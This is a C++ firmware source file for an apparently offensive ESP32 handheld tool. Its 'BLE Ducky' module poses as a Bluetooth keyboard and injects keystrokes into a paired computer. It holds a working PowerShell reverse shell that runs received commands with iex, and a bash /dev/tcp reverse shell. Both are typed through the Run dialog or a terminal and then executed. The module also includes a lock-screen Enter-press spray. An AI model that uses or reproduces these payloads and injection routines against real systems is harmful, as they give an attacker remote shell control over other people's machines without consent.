// ===========================================================================
// HailCat BleDucky - split out of bluetooth_attacks.cpp (Stage 3, Part C).
// Body is verbatim, including the namespace wrapper.
#include "bluetooth_attacks.h"
#include "ble/ble_common.h"
#include <BleKeyboard.h>
#include "shared.h"
#include "touch_buttons.h"
#include "utils.h"
#include "icon.h"
#include "nrf24_config.h"
#include "spi_manager.h"
#include "wp_loot_viewer.h"
#include <BLEDevice.h>
#include <BLEAdvertising.h>
#include <SPI.h>
#include <WiFi.h>
#include <SD.h>
#include "esp_gap_ble_api.h"
#include "esp_bt_main.h"
#include "esp_bt.h"
#include "esp_wifi.h"

// ===========================================================================

namespace BleDucky {

// ── Payload definitions ───────────────────────────────────────────────────
enum BdPayloadType {
    BD_REVSHELL_PS = 0,    // PowerShell reverse shell (Win+R)
    BD_REVSHELL_BASH,      // Bash reverse shell (Ctrl+Alt+T)
    BD_LOCKSCREEN,         // Lock screen credential spray
    BD_RICKROLL,           // Rick Roll (opens browser — CTF/demo)
    BD_CUSTOM_STRING,      // User text
    BD_PAYLOAD_COUNT       // 5
};

static const char* const BD_PAYLOAD_NAMES[] = {
    "RevShell PS",
    "RevShell Bash",
    "Lock Bypass",
    "Rick Roll",
    "Custom Text"
};

// Payload strings (PROGMEM)
static const char BD_PS_CMD[] PROGMEM =
    "powershell -NoP -W Hidden -Exec Bypass -C "
    "\"$c=New-Object Net.Sockets.TCPClient('LHOST',LPORT);"
    "$s=$c.GetStream();[byte[]]$b=0..65535|%{0};"
    "while(($i=$s.Read($b,0,$b.Length))-ne 0){"
    "$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);"
    "$r=(iex $d 2>&1|Out-String);"
    "$t=[text.encoding]::ASCII.GetBytes($r);"
    "$s.Write($t,0,$t.Length)}\"";

static const char BD_BASH_CMD[] PROGMEM =
    "bash -i >& /dev/tcp/LHOST/LPORT 0>&1";

static const char BD_RICKROLL_URL[] PROGMEM =
    "https://www.youtube.com/watch?v=dQw4w9WgXcQ";

// ── State ─────────────────────────────────────────────────────────────────
struct BdState {
    int     selectedPayload;
    bool    injecting;
    bool    connected;
    int     keystrokesTotal;
    int     keystrokesSent;
    char    customString[256];
    int     customLen;
};

static BdState* bd = nullptr;
static BleKeyboard* bleKb = nullptr;
static bool bdExitRequested = false;
static bool bdUiDrawn = false;
static unsigned long bdLastDisplay = 0;
static bool bdBleInitialized = false;

// Dirty-flag redraw — only repaint when state changes
static bool    bdPrevConnected = false;
static bool    bdDirty = true;

// ── Icon bar ──────────────────────────────────────────────────────────────
#define BD_ICON_NUM 3
static const int bdIconX[BD_ICON_NUM] = {SCALE_X(130), SCALE_X(170), 10};
static const unsigned char* const bdIcons[BD_ICON_NUM] = {
    bitmap_icon_start,     // Inject / Stop
    bitmap_icon_RIGHT,     // Next payload
    bitmap_icon_go_back    // Back
};

static void drawBdIconBar() {
    tft.drawLine(0, ICON_BAR_TOP, SCREEN_WIDTH, ICON_BAR_TOP, HALEHOUND_MAGENTA);
    tft.fillRect(0, ICON_BAR_Y, SCREEN_WIDTH, ICON_BAR_H, HALEHOUND_GUNMETAL);
    for (int i = 0; i < BD_ICON_NUM; i++) {
        tft.drawBitmap(bdIconX[i], ICON_BAR_Y, bdIcons[i], 16, 16, HALEHOUND_MAGENTA);
    }
    tft.drawLine(0, ICON_BAR_BOTTOM, SCREEN_WIDTH, ICON_BAR_BOTTOM, HALEHOUND_HOTPINK);
}

// ── Inject a single payload string via BLE keyboard ───────────────────────
static void injectPayload() {
    if (!bd || !bleKb || !bleKb->isConnected()) return;

    char payloadBuf[256];
    const char* payload = nullptr;

    switch (bd->selectedPayload) {
        case BD_REVSHELL_PS:
            // Win+R to open Run dialog
            bleKb->press(KEY_LEFT_GUI);
            bleKb->press('r');
            delay(30);
            bleKb->release('r');
            delay(10);
            bleKb->release(KEY_LEFT_GUI);
            delay(700);
            strncpy_P(payloadBuf, BD_PS_CMD, sizeof(payloadBuf) - 1);
            payloadBuf[sizeof(payloadBuf) - 1] = '\0';
            payload = payloadBuf;
            break;

        case BD_REVSHELL_BASH:
            // Ctrl+Alt+T to open terminal
            bleKb->press(KEY_LEFT_CTRL);
            bleKb->press(KEY_LEFT_ALT);
            bleKb->press('t');
            delay(30);
            bleKb->release('t');
            delay(10);
            bleKb->release(KEY_LEFT_ALT);
            bleKb->release(KEY_LEFT_CTRL);
            delay(900);
            strncpy_P(payloadBuf, BD_BASH_CMD, sizeof(payloadBuf) - 1);
            payloadBuf[sizeof(payloadBuf) - 1] = '\0';
            payload = payloadBuf;
            break;

        case BD_LOCKSCREEN:
            // Rapid Enter presses (attempts blank/common passwords)
            bd->keystrokesTotal = 10;
            for (int i = 0; i < 10 && bd->injecting; i++) {
                bleKb->write(KEY_RETURN);
                delay(200);
                bd->keystrokesSent = i + 1;
            }
            return;

        case BD_RICKROLL:
            // Win+R → browser URL
            bleKb->press(KEY_LEFT_GUI);
            bleKb->press('r');
            delay(30);
            bleKb->release('r');
            delay(10);
            bleKb->release(KEY_LEFT_GUI);
            delay(700);
            strncpy_P(payloadBuf, BD_RICKROLL_URL, sizeof(payloadBuf) - 1);
            payloadBuf[sizeof(payloadBuf) - 1] = '\0';
            payload = payloadBuf;
            break;

        case BD_CUSTOM_STRING:
            payload = bd->customString;
            break;

        default:
            payload = "echo HaleHound";
            break;
    }

    if (!payload) return;

    bd->keystrokesTotal = strlen(payload);
    bd->keystrokesSent = 0;

    // Type the payload character by character
    for (int i = 0; payload[i] && bd->injecting; i++) {
        if (!bleKb->isConnected()) {
            bd->connected = false;
            break;
        }
        bleKb->write((uint8_t)payload[i]);
        bd->keystrokesSent = i + 1;
        delay(50);  // 50ms between keystrokes (BLE is slower than NRF24)
    }

    // Press Enter to execute
    if (bd->injecting && bleKb->isConnected()) {
        delay(50);
        bleKb->write(KEY_RETURN);
    }

    bd->injecting = false;
}

// ── Draw main UI ──────────────────────────────────────────────────────────
static void drawBdDisplay() {
    int y = CONTENT_Y_START + 4;

    tft.fillRect(0, y, SCREEN_WIDTH, SCREEN_HEIGHT - y, TFT_BLACK);

    // Connection status
    tft.setTextSize(1);
    tft.setCursor(10, y);
    if (bd->connected) {
        tft.setTextColor(HALEHOUND_BRIGHT, TFT_BLACK);
        tft.print("CONNECTED");
    } else {
        tft.setTextColor(HALEHOUND_HOTPINK, TFT_BLACK);
        tft.print("WAITING FOR PAIR...");
    }
    y += 14;

    // Device name
    tft.setTextColor(HALEHOUND_MAGENTA, TFT_BLACK);
    tft.setCursor(10, y);
    tft.print("Name: HaleHound KB");
    y += 14;

    tft.drawLine(10, y, SCREEN_WIDTH - 10, y, HALEHOUND_HOTPINK);
    y += 6;

    // Payload selector
    tft.setTextColor(HALEHOUND_HOTPINK, TFT_BLACK);
    tft.setCursor(10, y);
    tft.print("PAYLOAD:");
    y += 12;

    for (int i = 0; i < BD_PAYLOAD_COUNT; i++) {
        tft.setCursor(20, y);
        if (i == bd->selectedPayload) {
            tft.setTextColor(HALEHOUND_BRIGHT, TFT_BLACK);
            tft.print("> ");
        } else {
            tft.setTextColor(HALEHOUND_GUNMETAL, TFT_BLACK);
            tft.print("  ");
        }
        tft.print(BD_PAYLOAD_NAMES[i]);
        y += 12;
    }

    y += 6;
    tft.drawLine(10, y, SCREEN_WIDTH - 10, y, HALEHOUND_HOTPINK);
    y += 6;

    // Injection status
    if (bd->injecting) {
        tft.setTextColor(HALEHOUND_HOTPINK, TFT_BLACK);
        tft.setCursor(10, y);
        tft.print("INJECTING...");
        y += 14;

        // Progress bar
        int barX = 10;
        int barW = SCREEN_WIDTH - 20;
        int barH = SCALE_H(14);
        tft.drawRect(barX, y, barW, barH, HALEHOUND_MAGENTA);
        int progress = 0;
        if (bd->keystrokesTotal > 0) {
            progress = (bd->keystrokesSent * (barW - 2)) / bd->keystrokesTotal;
        }
        tft.fillRect(barX + 1, y + 1, progress, barH - 2, HALEHOUND_HOTPINK);
        y += barH + 6;

        tft.setTextColor(HALEHOUND_MAGENTA, TFT_BLACK);
        tft.setCursor(10, y);
        tft.printf("SENT: %d/%d", bd->keystrokesSent, bd->keystrokesTotal);
    } else if (bd->keystrokesSent > 0) {
        tft.setTextColor(HALEHOUND_BRIGHT, TFT_BLACK);
        tft.setCursor(10, y);
        tft.print("INJECTION COMPLETE");
        y += 14;
        tft.setTextColor(HALEHOUND_MAGENTA, TFT_BLACK);
        tft.setCursor(10, y);
        tft.printf("SENT: %d keystrokes", bd->keystrokesSent);
    } else if (!bd->connected) {
        tft.setTextColor(HALEHOUND_GUNMETAL, TFT_BLACK);
        tft.setCursor(10, y);
        tft.print("Pair a device to begin");
    } else {
        tft.setTextColor(HALEHOUND_GUNMETAL, TFT_BLACK);
        tft.setCursor(10, y);
        tft.print("READY - Press START to inject");
    }
}

// ── Setup ─────────────────────────────────────────────────────────────────
void setup() {
    bdExitRequested = false;
    bdUiDrawn = false;
    bdLastDisplay = 0;
    bdBleInitialized = false;
    bdPrevConnected = false;
    bdDirty = true;

    // Allocate state
    if (bd) { free(bd); bd = nullptr; }
    bd = (BdState*)calloc(1, sizeof(BdState));
    if (!bd) {
        tft.fillScreen(TFT_BLACK);
        drawCenteredText(120, "HEAP ALLOC FAILED", HALEHOUND_HOTPINK, 2);
        return;
    }
    bd->selectedPayload = BD_RICKROLL;  // Default to safe demo payload

    tft.fillScreen(HALEHOUND_BLACK);
    drawStatusBar();

    drawGlitchText(SCALE_Y(55), "BLE DUCKY", &Nosifer_Regular10pt7b);

    drawBdIconBar();

    // Stop WiFi to free radio for BLE
    esp_wifi_stop();
    delay(100);

    // Release Classic BT memory (MANDATORY per MEMORY.md)
    releaseClassicBtMemory();

    // Initialize BLE Keyboard
    // ESP32-BLE-Keyboard calls BLEDevice::init() internally in begin()
    if (bleKb) { delete bleKb; bleKb = nullptr; }
    bleKb = new BleKeyboard("HaleHound KB", "HaleHound", 100);
    bleKb->begin();
    delay(150);  // Settle time before TX power set

    // Max BLE TX power
    esp_ble_tx_power_set(ESP_BLE_PWR_TYPE_DEFAULT, ESP_PWR_LVL_P9);
    esp_ble_tx_power_set(ESP_BLE_PWR_TYPE_ADV, ESP_PWR_LVL_P9);

    bdBleInitialized = true;
    drawBdDisplay();
    bdUiDrawn = true;

    #if CYD_DEBUG
    Serial.println("[BLE_DUCKY] Setup complete, advertising as 'HaleHound KB'");
    Serial.printf("[BLE_DUCKY] Free heap: %u\n", ESP.getFreeHeap());
    #endif
}

// ── Loop ──────────────────────────────────────────────────────────────────
void loop() {
    if (!bdUiDrawn) {
        touchButtonsUpdate();
        uint16_t tx, ty;
        if (getTouchPoint(&tx, &ty) || buttonPressed(BTN_BACK) || buttonPressed(BTN_BOOT)) {
            bdExitRequested = true;
        }
        return;
    }

    touchButtonsUpdate();

    // Update connection state
    if (bleKb) {
        bool wasConnected = bd->connected;
        bd->connected = bleKb->isConnected();
        if (bd->connected != wasConnected) {
            // Connection state changed — force redraw
            bdDirty = true;
            #if CYD_DEBUG
            Serial.printf("[BLE_DUCKY] %s\n", bd->connected ? "DEVICE CONNECTED" : "DEVICE DISCONNECTED");
            #endif
        }
    }

    uint16_t tx, ty;
    if (getTouchPoint(&tx, &ty)) {
        if (ty >= ICON_BAR_TOUCH_TOP && ty <= ICON_BAR_TOUCH_BOTTOM) {
            // Back
            if (tx < 40) {
                bdExitRequested = true;
                return;
            }
            // Inject / Stop
            if (tx >= bdIconX[0] - 10 && tx < bdIconX[0] + 25) {
                waitForTouchRelease();
                delay(200);
                if (bd->injecting) {
                    bd->injecting = false;
                } else if (bd->connected) {
                    bd->injecting = true;
                    bd->keystrokesSent = 0;
                    bd->keystrokesTotal = 0;
                    bdDirty = true;
                    drawBdDisplay();
                    injectPayload();  // Runs on Core 1 (BLE lib handles its own tasks)
                }
                return;
            }
            // Next payload
            if (tx >= bdIconX[1] - 10 && tx < bdIconX[1] + 25) {
                waitForTouchRelease();
                delay(200);
                bd->selectedPayload = (bd->selectedPayload + 1) % BD_PAYLOAD_COUNT;
                bdDirty = true;
                return;
            }
        }
    }

    if (buttonPressed(BTN_BACK) || buttonPressed(BTN_BOOT)) {
        bdExitRequested = true;
        return;
    }

    // Only redraw when state actually changes — prevents screen flash
    if (bdDirty && millis() - bdLastDisplay >= 100) {
        drawBdDisplay();
        bdLastDisplay = millis();
        bdDirty = false;
    }
}

bool isExitRequested() {
    return bdExitRequested;
}

void cleanup() {
    bd->injecting = false;

    if (bleKb) {
        bleKb->end();
        delete bleKb;
        bleKb = nullptr;
    }

    // Deinit BLE — use deinit(false) per MEMORY.md (deinit(true) is broken)
    if (bdBleInitialized) {
        BLEDevice::deinit(false);
        bdBleInitialized = false;
    }

    if (bd) { free(bd); bd = nullptr; }
    bdExitRequested = false;
    bdUiDrawn = false;

    #if CYD_DEBUG
    Serial.println("[BLE_DUCKY] Cleanup complete");
    #endif
}

}  // namespace BleDucky
